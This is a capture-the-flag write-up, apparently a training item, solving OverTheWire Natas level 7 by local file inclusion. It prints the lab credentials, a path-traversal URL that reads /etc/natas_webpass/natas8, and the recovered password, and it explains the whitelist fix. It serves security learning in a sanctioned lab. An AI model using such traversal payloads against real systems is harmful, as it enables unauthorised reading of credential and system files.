INSTRUCTION:

http://natas7.natas.labs.overthewire.org
username: natas7   password: 7z3hEENjQtflzgnT29q7wAvMNfZdh0i9
The page has two links: "Home" and "About". Clicking them changes the url to ?page=home and ?page=about. Theres also an HTML comment hint: "hint: password for webuser natas8 is in /etc/natas_webpass/natas8". Goal: natas8 password.

SOLUTION:

the url is ?page=home and the page content changes with it, so the server is doing something like include($_GET['page']). if it includes whatever filename i give it without sanitizing, i can make it include ANY file on the box. thats Local File Inclusion (LFI).

first i poke it to confirm. i ask for a file that doesnt exist:
http://natas7.natas.labs.overthewire.org/index.php?page=home.php
-> Warning: include(home.php): failed to open stream ... in /var/www/natas/natas7/index.php on line 21
that error confirms it just feeds my input straight into include().

the hint already told me the prize is at /etc/natas_webpass/natas8. so i climb up to the root with ../ a bunch of times and walk into /etc:
http://natas7.natas.labs.overthewire.org/index.php?page=../../../../../../etc/natas_webpass/natas8

(extra ../ dont hurt, once youre at / you cant go higher.) the page prints:
DBfUBfqQG69KvJvJ1iAbMoIpwSNQ9bWe

password for natas8:
DBfUBfqQG69KvJvJ1iAbMoIpwSNQ9bWe

KNOWLEDGE:

Local File Inclusion happens when a script builds a file path from user input (include($_GET['page'])) without validation, letting an attacker read/execute arbitrary local files. "../" means "go up one directory" (path traversal); chaining it walks out of the webroot to anywhere on the filesystem like /etc/passwd. fix: never include user input directly, use a whitelist of allowed pages. if php were configured with allow_url_include this could even become Remote File Inclusion (pull a file off MY server) = full RCE.
